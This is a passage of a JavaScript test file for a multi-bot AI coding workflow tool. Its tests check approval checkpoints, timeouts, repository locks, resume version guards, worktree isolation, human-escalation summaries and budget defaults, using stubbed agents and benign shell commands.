    agent.create = () => engineer;
    return { agent, engineer };
  };
  const shellOk = async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" });

  const first = mkAgent();
  const seen = [];
  const resOk = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full", approval: "both" },
    { agent: first.agent, prompt: fakePrompt, shell: shellOk, checkpoint: async (p) => { seen.push(p.name); return true; }, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(resOk.ok, true);
  assert.deepEqual(seen, ["approve-before-write", "approve-final"]);

  const second = mkAgent();
  let call = 0;
  const resDeny = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full", approval: "both" },
    { agent: second.agent, prompt: fakePrompt, shell: shellOk, checkpoint: async () => { call += 1; return call === 1; }, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(resDeny.ok, false);
  assert.match(resDeny.history.join("\n"), /approve-final 被拒绝/);
});

test("featureFlow 审批门 final 拒绝在成功前拦下", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": "x\n", "src/a.test.js": TEST_SRC });
  const engineer = { sends: [], send: async () => "done" };
  const agent = async (text, options) => {
    if (options.agentBot === "researcher") return { summary: "plan", relevantFiles: [], testCommands: [] };
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const shellOk = async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" });
  const names = [];
  const result = await featureFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, approval: "final" },
    { agent, prompt: fakePrompt, shell: shellOk, checkpoint: async (p) => { names.push(p.name); return false; }, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.deepEqual(names, ["approve-final"]);
  assert.match(result.history.join("\n"), /approve-final 被拒绝/);
});

test("readProjectDefaults 读取 approval", () => {
  const defaults = readProjectDefaults(projectDir({ approval: "both", parallel: true, isolate: false }), { trusted: true });
  assert.equal(defaults.approval, "both");
  assert.equal(defaults.parallel, true);
  assert.equal(defaults.isolate, false);
  assert.equal(readProjectDefaults(projectDir({ approval: "bogus" }), { trusted: true }).approval, undefined);
});

test("timeoutMs 覆盖各节点超时（含 engineer handle create/send）", async () => {
  const dir = makeGitRepo({ "src/a.js": "x\n" });
  const seen = [];
  const agent = async (text, options) => {
    seen.push({ kind: "agent", bot: options.agentBot, timeoutMs: options.timeoutMs });
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = (options) => {
    seen.push({ kind: "create", bot: options.agentBot, timeoutMs: options.timeoutMs });
    return {
      sends: [],
      send: async (text, options2) => {
        seen.push({ kind: "send", timeoutMs: options2?.timeoutMs });
        return "done";
      },
    };
  };
  const shellOk = async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" });
  await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full", timeoutMs: 600000 },
    { agent, prompt: fakePrompt, shell: shellOk, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(seen.find((s) => s.kind === "agent" && s.bot === "troubleshooter").timeoutMs, 600000);
  assert.equal(seen.find((s) => s.kind === "create").timeoutMs, 600000);
  assert.equal(seen.find((s) => s.kind === "send").timeoutMs, 600000);
  assert.equal(fixFlow.input.properties.timeoutMs.maximum, 1800000);
  assert.equal(featureFlow.input.properties.timeoutMs.maximum, 1800000);
});

test("readProjectDefaults 读取 timeoutMs 并过滤越界值", () => {
  assert.equal(readProjectDefaults(projectDir({ timeoutMs: 1800000 }), { trusted: true }).timeoutMs, 1800000);
  assert.equal(readProjectDefaults(projectDir({ timeoutMs: 1000 }), { trusted: true }).timeoutMs, undefined);
  assert.equal(readProjectDefaults(projectDir({ timeoutMs: 1800001 }), { trusted: true }).timeoutMs, undefined);
  assert.equal(readProjectDefaults(projectDir({ timeoutMs: 99999999 }), { trusted: true }).timeoutMs, undefined);
});

// ---------------------------------------------------------------------------
// 0.15.0 审查修复回归（H1/H2/M3/M4/M5/M6/M7）
// ---------------------------------------------------------------------------

test("H1: shell 门禁超时 reject 不会打断流程，按 exitCode -1 走失败重试", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const engineer = {
    send: async () => {
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "fixed";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const shell = async (cmd, options) => {
    if (String(cmd).includes("npm test")) {
      seenTimeout = options?.timeoutMs;
      throw new Error("Shell command timed out after 600000ms");
    }
    return { exitCode: 0, stdout: "ok", stderr: "" };
  };
  let seenTimeout;
  const result = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, mode: "full", timeoutMs: 600000 },
    { agent, prompt: fakePrompt, shell, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.equal(result.rounds, 1, "应进入完整重试循环并耗尽 1 轮，而不是提前 catch 成 rounds=0");
  assert.equal(result.gate.exitCode, -1);
  assert.match(result.gate.output, /超时/);
  assert.equal(seenTimeout, 600000, "门禁 shell 超时应跟随 timeoutMs");
  assert.match(result.history.join("\n"), /确定性门禁 `npm test` 退出码 -1/);
});

test("H1: runRevertRed 在 shell reject 时返回 unreliable 而不是抛出", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const baseline = snapshotBaseline(dir, repoFiles(dir));
  const badShell = async () => {
    throw new Error("Shell command timed out after 600000ms");
  };
  const res = await runRevertRed(badShell, dir, baseline, "npm test");
  assert.ok(res.unreliable, JSON.stringify(res));
  assert.match(res.output ?? "", /超时/);
});

test("H1: nativePipelineFlow 异常被 catch，返回已完成的 results 与 error history", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": "x\n" });
  const agent = async () => {
    throw new Error("provider boom");
  };
  agent.create = () => ({ send: async () => "done" });
  const result = await nativePipelineFlow.run(
    { task: "custom task", workstream: "I1", maxRounds: 1, verifyCommand: "npm test" },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "ok", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.ok(Array.isArray(result.results));
  assert.match(result.history.join("\n"), /error: provider boom/);
});

test("H2: headless checkpoint 不支持时审批门跳过并记 history，不误判为被拒绝", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const engineer = {
    send: async () => {
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "fixed";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const checkpoint = async () => {
    throw new Error("Headless CLI checkpoints are unsupported");
  };
  const shell = async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" });
  const result = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full", approval: "pre-fix" },
    { agent, prompt: fakePrompt, shell, checkpoint, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.match(result.history.join("\n"), /approval: approve-before-write 跳过（headless 环境不支持 checkpoint）/);
});

test("M3: worktree 应用时带上 .gitignore 命中的新文件并在 history 说明", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC, ".gitignore": "notes.local\n" });
  let activeCwd = dir;
  const shell = async (cmd) => realShellIn(activeCwd)(cmd);
  const withWorktree = async (name, cb) => {
    const wt = realpathSync(mkdtempSync(join(tmpdir(), "wf-wt-ign-")));
    cpSync(dir, wt, { recursive: true });
    const prev = activeCwd;
    activeCwd = wt;
    try {
      return await cb({ path: wt, branch: `wf/${name}` });
    } finally {
      activeCwd = prev;
    }
  };
  const engineer = {
    send: async () => {
      writeFileSync(join(activeCwd, "src/a.js"), FIXED);
      writeFileSync(join(activeCwd, "notes.local"), "local note\n");
      return "fixed + ignored note";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1 },
    { agent, prompt: fakePrompt, shell, withWorktree, phase: () => {}, log: () => {}, run: { cwd: dir, runId: "ign12345-dead" } },
  );
  assert.equal(result.ok, true);
  assert.equal(readFileSync(join(dir, "notes.local"), "utf8"), "local note\n");
  assert.match(result.history.join("\n"), /同时应用了 \.gitignore 命中的新文件：notes\.local/);
});

test("M5: runRevertRed 预检与回退副本对软链处理一致，不假报 red-ok", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "target.js": "export const a = 1;\n", "src/a.test.js": "t\n" });
  symlinkSync("target.js", join(dir, "link.js"));
  const baseline = snapshotBaseline(dir, repoFiles(dir));
  const res = await runRevertRed(realShellIn(dir), dir, baseline, "test -f link.js");
  assert.ok(res.unreliable, `软链在两个副本中都被跳过，预检应失败为 unreliable：${JSON.stringify(res)}`);
});

test("M6: 隔离 worktree 下仍能用主仓库 .pi/agents 的项目级 bot", () => {
  const main = mkdtempSync(join(tmpdir(), "wf-main-"));
  mkdirSync(join(main, ".pi", "agents"), { recursive: true });
  writeFileSync(join(main, ".pi", "agents", "custom-bot.md"), "---\ntools: read\n---\nPROJECT BOT\n");
  const wt = mkdtempSync(join(tmpdir(), "wf-wt-bot-"));
  const configuration = { tools: [], skills: [], extensions: [], systemPromptAppend: "" };
  prepareAgentBot(configuration, {
    options: { agentBot: "custom-bot" },
    cwd: wt,
    projectCwd: main,
    projectTrusted: true,
    agentDir: AGENT_DIR,
  });
  assert.match(configuration.systemPromptAppend, /PROJECT BOT/);
  assert.deepEqual(configuration.tools, ["!*", "read"]);
});

test("M7: nativePipelineFlow schema 接受 taskIds 并按它过滤 dryRun 计划", async () => {
  const dir = makeGitRepo({ "a": "x\n" });
  const result = await nativePipelineFlow.run(
    { wave: "all", workstream: "all", taskIds: ["B-OPENAPI-CI"], dryRun: true },
    { agent: async () => ({}), prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.equal(result.plan.length, 1);
  assert.match(result.plan[0], /B-OPENAPI-CI/);
  assert.equal(nativePipelineFlow.input.properties.taskIds.type, "array");
});

// ---------------------------------------------------------------------------
// 0.17.0 shell 观测 + revert-red 去冗余
// ---------------------------------------------------------------------------

test("0.17: checks 记录 shell 调用统计；verifyCommand 默认跑 3 次（gate + sanity + revert）", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const engineer = {
    send: async () => {
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "fixed";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1 },
    { agent, prompt: fakePrompt, shell: realShellIn(dir), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.equal(result.checks.revertRed, "red-ok");
  assert.equal(result.checks.shellCalls, 3);
  assert.equal(result.checks.verifyRuns, 3);
  assert.equal(result.checks.gateRuns, 1);
  assert.ok(result.checks.shellMs >= 0);
  assert.ok(typeof result.gate.durationMs === "number");
});

test("0.17: revertRed=off 只跑 1 次门禁；auto 对慢门禁自动跳过；on 强制跑 revert-red", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const mk = () => {
    const engineer = {
      send: async () => {
        writeFileSync(join(dir, "src/a.js"), FIXED);
        return "fixed";
      },
    };
    const agent = async (text, options) => {
      if (options.agentBot === "code-reviewer") return reviewPass;
      throw new Error(`unexpected ${options.agentBot}`);
    };
    agent.create = () => engineer;
    return agent;
  };
  const shellOk = async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" });

  const off = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, revertRed: "off" },
    { agent: mk(), prompt: fakePrompt, shell: shellOk, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(off.ok, true);
  assert.match(off.checks.revertRed, /^skipped: revertRed=off/);
  assert.equal(off.checks.shellCalls, 1);
  assert.equal(off.checks.verifyRuns, 1);
  assert.match(off.history.join("\n"), /revert-red 未生效/);

  const prev = process.env.PI_WORKFLOW_HEAVY_GATE_MS;
  process.env.PI_WORKFLOW_HEAVY_GATE_MS = "5";
  try {
    const slowShell = async (cmd) => {
      await new Promise((resolve) => setTimeout(resolve, 15));
      return { exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" };
    };
    const auto = await fixFlow.run(
      { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, revertRed: "auto" },
      { agent: mk(), prompt: fakePrompt, shell: slowShell, phase: () => {}, log: () => {}, run: { cwd: dir } },
    );
    assert.equal(auto.ok, true);
    assert.match(auto.checks.revertRed, /^skipped: verifyCommand 耗时 .*自动跳过 revert-red/);
    assert.equal(auto.checks.shellCalls, 1);

    const on = await fixFlow.run(
      { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, revertRed: "on" },
      { agent: mk(), prompt: fakePrompt, shell: slowShell, phase: () => {}, log: () => {}, run: { cwd: dir } },
    );
    assert.equal(on.ok, true);
    assert.equal(on.checks.revertRed, "red-ok");
    assert.equal(on.checks.shellCalls, 3);
    assert.equal(on.checks.gateRuns, 1);
  } finally {
    if (prev === undefined) delete process.env.PI_WORKFLOW_HEAVY_GATE_MS;
    else process.env.PI_WORKFLOW_HEAVY_GATE_MS = prev;
  }
});

test("0.17: readProjectDefaults 读取 revertRed，过滤非法值", () => {
  assert.equal(readProjectDefaults(projectDir({ revertRed: "off" }), { trusted: true }).revertRed, "off");
  assert.equal(readProjectDefaults(projectDir({ revertRed: "maybe" }), { trusted: true }).revertRed, undefined);
});

test("0.17: nativePipelineFlow 记录 shell 调用统计与单任务 gateMs", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": "x\n" });
  const agent = async (text, options) => {
    if (options.agentBot === "qa") return { passed: true, summary: "ok", failures: [] };
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => ({ send: async () => "done" });
  const result = await nativePipelineFlow.run(
    { task: "custom task", workstream: "I1", maxRounds: 1, verifyCommand: "npm test" },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "ok", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.equal(result.shellCalls, 1);
  assert.equal(result.verifyRuns, 1);
  assert.ok(result.shellMs >= 0);
  assert.equal(typeof result.results[0].gateMs, "number");
});

// ---------------------------------------------------------------------------
// 0.18.0 生产级缺口：并发锁 / resume 版本保护 / nativePipelineFlow worktree 隔离
// ---------------------------------------------------------------------------

test("0.18: acquireRepoLock 并发拒绝、死 pid 残留锁回收、release 释放", () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-lock-"));
  const first = acquireRepoLock(dir, { flow: "fix", runId: "r1" });
  assert.equal(first.ok, true);
  const second = acquireRepoLock(dir, { flow: "feature", runId: "r2" });
  assert.equal(second.ok, false);
  assert.match(second.reason, /同一仓库已有 workflow 正在运行（flow=fix, pid=/);
  // 模拟持锁进程已死：写入死 pid 后应能回收
  writeFileSync(first.file, JSON.stringify({ pid: 999999, token: "dead", flow: "fix", runId: "dead" }));
  const third = acquireRepoLock(dir, { flow: "fix", runId: "r3" });
  assert.equal(third.ok, true);
  third.release();
  const fourth = acquireRepoLock(dir, { flow: "fix", runId: "r4" });
  assert.equal(fourth.ok, true);
  fourth.release();
  assert.equal(existsSync(fourth.file), false);
});

test("0.18: 同一仓库并发 fixFlow 被互斥锁拒绝，不会互相踩工作区", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const makeCtx = (sends) => {
    const engineer = {
      send: async () => {
        sends.push(1);
        await new Promise((resolve) => setTimeout(resolve, 120));
        writeFileSync(join(dir, "src/a.js"), FIXED);
        return "fixed";
      },
    };
    const agent = async (text, options) => {
      if (options.agentBot === "code-reviewer") return reviewPass;
      throw new Error(`unexpected ${options.agentBot}`);
    };
    agent.create = () => engineer;
    return {
      agent,
      prompt: fakePrompt,
      shell: async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" }),
      phase: () => {},
      log: () => {},
      run: { cwd: dir, runId: "lockflow-1" },
    };
  };
  const sends = [];
  const ctx = makeCtx(sends);
  const firstPromise = fixFlow.run({ task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, revertRed: "off" }, ctx);
  await new Promise((resolve) => setTimeout(resolve, 30));
  const second = await fixFlow.run({ task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, revertRed: "off" }, ctx);
  const first = await firstPromise;
  assert.equal(first.ok, true);
  assert.equal(second.ok, false);
  assert.equal(second.rounds, 0);
  assert.match(second.history.join("\n"), /^lock: 同一仓库已有 workflow 正在运行/m);
  assert.equal(sends.length, 1, "第二个 run 不应调用 engineer");
});

test("0.18: stampResumeGuard 写入 __implementation；旧版本 args 被 resume 保护拒绝", async () => {
  const input = { script: "return await fixFlow(args)", args: { task: "x" } };
  stampResumeGuard(input);
  assert.equal(input.args.__implementation, IMPLEMENTATION);

  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const engineer = { sends: [], send: async () => "should not run" };
  const agent = async (text, options) => {
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, __implementation: "0.0.1+deadbeef" },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.equal(result.rounds, 0);
  assert.match(result.history.join("\n"), /源码版本不匹配（该 run 创建于 0\.0\.1\+deadbeef/);
  assert.equal(engineer.sends.length, 0);

  const dry = await nativePipelineFlow.run(
    { wave: "w1", workstream: "B", dryRun: true, __implementation: "0.0.1+deadbeef" },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(dry.ok, false);
  assert.match(dry.history.join("\n"), /源码版本不匹配/);

  stampResumeGuard({ script: "return await reviewLoop(args)", args: { task: "x" } });
  const unrelated = { script: "return await reviewLoop(args)", args: { task: "x" } };
  stampResumeGuard(unrelated);
  assert.equal(unrelated.args.__implementation, undefined);
});

test("0.18: nativePipelineFlow 默认 worktree 隔离，失败不应用改动回主工作区", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  let activeCwd = dir;
  const withWorktree = async (name, cb) => {
    const wt = realpathSync(mkdtempSync(join(tmpdir(), "wf-native-wt-")));
    cpSync(dir, wt, { recursive: true });
    const prev = activeCwd;
    activeCwd = wt;
    try {
      return await cb({ path: wt, branch: `wf/${name}` });
    } finally {
      activeCwd = prev;
    }
  };
  const mkCtx = (qaPass) => {
    const engineer = {
      send: async () => {
        writeFileSync(join(activeCwd, "src/a.js"), FIXED);
        return "fixed";
      },
    };
    const agent = async (text, options) => {
      if (options.agentBot === "qa") return { passed: qaPass, summary: qaPass ? "ok" : "fail", failures: qaPass ? [] : ["fail"] };
      if (options.agentBot === "code-reviewer") return reviewPass;
      throw new Error(`unexpected ${options.agentBot}`);
    };
    agent.create = () => engineer;
    return {
      agent,
      prompt: fakePrompt,
      shell: async (cmd) => realShellIn(activeCwd)(cmd),
      withWorktree,
      phase: () => {},
      log: () => {},
      run: { cwd: dir, runId: "native-iso-1" },
    };
  };
  const okRes = await nativePipelineFlow.run(
    { task: "custom fix", workstream: "I1", maxRounds: 1, verifyCommand: "npm test" },
    mkCtx(true),
  );
  assert.equal(okRes.ok, true);
  assert.equal(okRes.worktree.applied, true);
  assert.equal(readFileSync(join(dir, "src/a.js"), "utf8"), FIXED);

  // 重置主工作区后跑失败场景：改动应留在 worktree，不应用到主工作区
  writeFileSync(join(dir, "src/a.js"), BUGGY);
  const failRes = await nativePipelineFlow.run(
    { task: "custom fix", workstream: "I1", maxRounds: 1, verifyCommand: "npm test" },
    mkCtx(false),
  );
  assert.equal(failRes.ok, false);
  assert.equal(failRes.worktree.applied, false);
  assert.equal(readFileSync(join(dir, "src/a.js"), "utf8"), BUGGY);
});

// ---------------------------------------------------------------------------
// 0.19.0 needsHuman / blocked 结构化升级
// ---------------------------------------------------------------------------

test("0.19: fixFlow diagnose blocked 立即终止不调用 engineer，needsHuman 汇总", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-needs-fix-"));
  const { ctx, engineer } = fakeContext(
    [{ bot: "troubleshooter", value: { ...diagnose, blocked: ["缺少不可替代的生产凭据"], needsHuman: ["确认凭据归属"] } }],
    dir,
  );
  const result = await fixFlow.run({ task: "修 bug", maxRounds: 1 }, ctx);
  assert.equal(result.ok, false);
  assert.equal(result.rounds, 0);
  assert.equal(engineer.sends.length, 0);
  assert.match(result.history.join("\n"), /blocked: diagnose — 缺少不可替代的生产凭据/);
  assert.ok(result.needsHuman.some((x) => x.includes("diagnose.blocked: 缺少不可替代的生产凭据")));
  assert.ok(result.needsHuman.some((x) => x.includes("diagnose: 确认凭据归属")));
});

test("0.19: featureFlow research blocked 终止；openQuestions 仅 advisory 汇总不阻断", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-needs-feat-"));
  const blockedCtx = fakeContext(
    [{ bot: "researcher", value: { summary: "需要数据库", relevantFiles: ["a.js"], blocked: ["需要生产数据库权限"], needsHuman: ["确认是否可用测试库"] } }],
    dir,
  );
  const blockedRes = await featureFlow.run({ task: "新功能", maxRounds: 1 }, blockedCtx.ctx);
  assert.equal(blockedRes.ok, false);
  assert.equal(blockedRes.rounds, 0);
  assert.equal(blockedCtx.engineer.sends.length, 0);
  assert.match(blockedRes.history.join("\n"), /blocked: research — 需要生产数据库权限/);
  assert.ok(blockedRes.needsHuman.some((x) => x.includes("research.blocked: 需要生产数据库权限")));

  const okCtx = fakeContext(
    [
      { bot: "researcher", value: { summary: "可行性 OK", relevantFiles: ["a.js"], openQuestions: ["是否需要兼容旧版格式"] } },
      { bot: "qa", value: verifyPass },
      { bot: "code-reviewer", value: reviewPass },
    ],
    dir,
  );
  const okRes = await featureFlow.run({ task: "新功能", maxRounds: 1 }, okCtx.ctx);
  assert.equal(okRes.ok, true);
  assert.ok(okRes.needsHuman.some((x) => x.includes("research.openQuestions: 是否需要兼容旧版格式")));
});

test("0.19: review needsHuman 汇总到结果并进入 final 审批 context", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-needs-review-"));
  const { ctx } = fakeContext(
    [
      { bot: "troubleshooter", value: diagnose },
      { bot: "qa", value: verifyPass },
      { bot: "code-reviewer", value: { ...reviewPass, needsHuman: ["建议人工复核 API 兼容性"] } },
    ],
    dir,
  );
  const approvals = [];
  ctx.checkpoint = async (payload) => {
    approvals.push(payload);
    return true;
  };
  const result = await fixFlow.run({ task: "修 bug", maxRounds: 1, approval: "final" }, ctx);
  assert.equal(result.ok, true);
  assert.ok(result.needsHuman.includes("review: 建议人工复核 API 兼容性"));
  assert.equal(approvals.length, 1);
  assert.deepEqual(approvals[0].context.needsHuman, ["review: 建议人工复核 API 兼容性"]);
});

test("0.19: nativePipelineFlow 汇总 review needsHuman 到 task result", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-needs-native-"));
  const engineer = { send: async () => "done" };
  const agent = async (text, options) => {
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return { ...reviewPass, needsHuman: ["真机未验证"] };
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await nativePipelineFlow.run(
    { task: "custom task", workstream: "I1", maxRounds: 1 },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "ok", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.ok(result.results[0].needsHuman.includes("review: 真机未验证"));
});

// ---------------------------------------------------------------------------
// 0.20.0 动态 workflow：bot 清单报错 + scriptPath 预算/resume 保护
// ---------------------------------------------------------------------------

test("0.20: listAvailableBots 汇总全局与项目 bot；未知 agentBot 报错列出可用项", () => {
  const globalBots = listAvailableBots({ agentDir: AGENT_DIR });
  assert.ok(globalBots.includes("code-reviewer"));
  assert.ok(globalBots.includes("qa"));

  const project = mkdtempSync(join(tmpdir(), "wf-bots-proj-"));
  mkdirSync(join(project, ".pi", "agents"), { recursive: true });
  writeFileSync(join(project, ".pi", "agents", "custom-bot.md"), "---\ntools: read\n---\nCUSTOM\n");
  const trusted = listAvailableBots({ agentDir: AGENT_DIR, projectTrusted: true, cwd: project, projectCwd: project });
  assert.ok(trusted.includes("custom-bot"));
  assert.ok(trusted.includes("code-reviewer"));
  const untrusted = listAvailableBots({ agentDir: AGENT_DIR, projectTrusted: false, cwd: project, projectCwd: project });
  assert.ok(!untrusted.includes("custom-bot"));

  const configuration = { tools: [], skills: [], extensions: [], systemPromptAppend: "" };
  assert.throws(
    () => prepareAgentBot(configuration, { options: { agentBot: "no-such-bot" }, cwd: "/tmp", agentDir: AGENT_DIR }),
    /Unknown agentBot "no-such-bot".*available: .*code-reviewer/,
  );
});

test("0.20: scriptPath 指向固定流程时注入默认预算与 resume 戳；动态脚本不注入预算", () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-scriptpath-"));
  writeFileSync(join(dir, "saved-fix.js"), "return await fixFlow(args);\n");
  writeFileSync(join(dir, "custom-audit.js"), "return await agent('audit', { timeoutMs: 300000 });\n");

  const saved = { scriptPath: "saved-fix.js", args: { task: "x" } };
  assert.deepEqual(injectDefaultBudget(saved, dir), DEFAULT_WORKFLOW_BUDGET);
  stampResumeGuard(saved, dir);
  assert.equal(saved.args.__implementation, IMPLEMENTATION);

  const custom = { scriptPath: "custom-audit.js", args: { items: ["a"] } };
  assert.equal(injectDefaultBudget(custom, dir), undefined);
  stampResumeGuard(custom, dir);
  assert.equal(custom.args.__implementation, IMPLEMENTATION, "scriptPath 动态脚本也打 resume 戳");

  // 绝对路径 scriptPath 同样生效
  const abs = { scriptPath: join(dir, "saved-fix.js"), args: { task: "x" } };
  assert.deepEqual(injectDefaultBudget(abs, "/tmp"), DEFAULT_WORKFLOW_BUDGET);

  // 无 args 的 scriptPath 也要打 resume 戳
  const noArgs = { scriptPath: "saved-fix.js" };
  assert.deepEqual(injectDefaultBudget(noArgs, dir), DEFAULT_WORKFLOW_BUDGET);
  stampResumeGuard(noArgs, dir);
  assert.deepEqual(noArgs.args, { __implementation: IMPLEMENTATION });
});

test("0.20: tool_call 钩子按 ctx.cwd 解析 relative scriptPath", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-hook-cwd-"));
  writeFileSync(join(dir, "saved-feature.js"), "return await featureFlow(args);\n");
  const handlers = {};
  registerBudgetHook({ on: (event, handler) => { handlers[event] = handler; } });
  const call = { toolName: "workflow", input: { scriptPath: "saved-feature.js", args: { task: "x" } } };
  await handlers.tool_call(call, { cwd: dir });
  assert.deepEqual(call.input.budget, DEFAULT_WORKFLOW_BUDGET);
  assert.equal(call.input.args.__implementation, IMPLEMENTATION);
});

test("0.20: 默认预算收紧；timeoutMs>300000 与 fast+长任务写 warn", async () => {
  assert.deepEqual(DEFAULT_WORKFLOW_BUDGET, {
    tokens: { soft: 250000, hard: 500000 },
    agentLaunches: { soft: 6, hard: 12 },
    durationMs: { soft: 1800000, hard: 3600000 },
  });
  const dir = mkdtempSync(join(tmpdir(), "wf-warn-"));
  const { ctx } = fakeContext(
    [
      { bot: "troubleshooter", value: diagnose },
      { bot: "qa", value: verifyPass },
      { bot: "code-reviewer", value: reviewPass },
    ],
    dir,
  );
  const longTask = "需求描述".repeat(200);
  const result = await fixFlow.run({ task: longTask, maxRounds: 1, mode: "fast", timeoutMs: 600000 }, ctx);
  assert.equal(result.ok, true);
  const history = result.history.join("\n");
  assert.match(history, /warn: timeoutMs=600000 > 300000/);
  assert.match(history, /warn: fast 模式跳过调研/);
});

